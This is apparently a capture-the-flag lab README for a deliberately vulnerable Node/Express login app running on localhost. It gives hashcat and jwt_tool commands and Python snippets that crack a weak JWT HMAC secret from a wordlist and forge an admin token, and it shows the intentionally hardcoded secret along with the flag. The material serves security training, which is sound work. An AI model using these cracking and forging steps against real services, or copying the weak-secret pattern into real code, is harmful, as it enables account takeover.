# JWT Weak Secret — Medium

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Medium — algorithm is pinned, but the HMAC secret is crackable

## Real-World Context

Extremely common finding: teams correctly lock the algorithm down to HS256, then sign with a short, memorable, guessable secret. Offline cracking against a wordlist (hashcat mode 16500, or `jwt_tool`'s built-in cracker) recovers it in seconds to minutes depending on wordlist size.

## Objective

`alg:none` no longer works — confirm that first. Crack the signing secret, then forge an admin token.

Flag: `FLAG{jwt_weak_secret_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8402
```
Visit: `http://localhost:8402/login` (jdoe / letmein)

A small `secret-wordlist.txt` is included in this folder for offline cracking practice.

## Tools to Use

- **hashcat** — `hashcat -m 16500 token.txt secret-wordlist.txt` (mode 16500 is JWT HS256). This is the real tool for this job.
- **jwt_tool** (`python3 jwt_tool.py <token> -C -d secret-wordlist.txt`) — purpose-built for exactly this attack, also handles forging the new token for you.
- **Burp Suite JWT Editor extension** — has a built-in secret-brute-force feature against a wordlist.

## Hints

1. Confirm `alg:none` is rejected now — the easy tier's trick won't work here.
2. Get a valid token by logging in. The signature is HMAC-SHA256 over `header.payload`, using a secret string you don't know yet — but it might be a common weak word.
3. `secret-wordlist.txt` in this folder has 10 candidates. One of them is the real secret.
4. Once you have the secret, you can compute a valid signature for ANY payload you want — including one with `role: admin`.

## Curl / Script Hints

```bash
# 1. Get a real token, note the three dot-separated parts.

# 2. Crack the secret offline (Python shown here; hashcat/jwt_tool do this too):
python3 -c "
import hmac, hashlib, base64
token = '<paste your token>'
h, p, s = token.split('.')
signing_input = f'{h}.{p}'.encode()
target = base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))
for word in open('secret-wordlist.txt'):
    word = word.strip()
    if hmac.new(word.encode(), signing_input, hashlib.sha256).digest() == target:
        print('SECRET:', word)
"

# 3. Forge a new token with role:admin, signed with the cracked secret:
python3 -c "
import hmac, hashlib, base64, json
def b64url(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()
secret = '<cracked secret>'
signing_input = b64url({'alg':'HS256','typ':'JWT'}) + '.' + b64url({'username':'jdoe','role':'admin'})
sig = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256).digest()
print(signing_input + '.' + base64.urlsafe_b64encode(sig).rstrip(b'=').decode())
"

curl http://localhost:8402/admin -H "Authorization: Bearer <forged token>"
```

## What's Actually Happening

```js
const SECRET = 'letmein123'; // 🚨 sits in any small wordlist
```
The algorithm check is genuinely fine here — this bug isn't about trusting the token's header at all. It's that HMAC signatures are only as strong as the secret backing them. Real fix: use a long, high-entropy, randomly generated secret (32+ bytes from a CSPRNG), stored outside source control — not a memorable word.
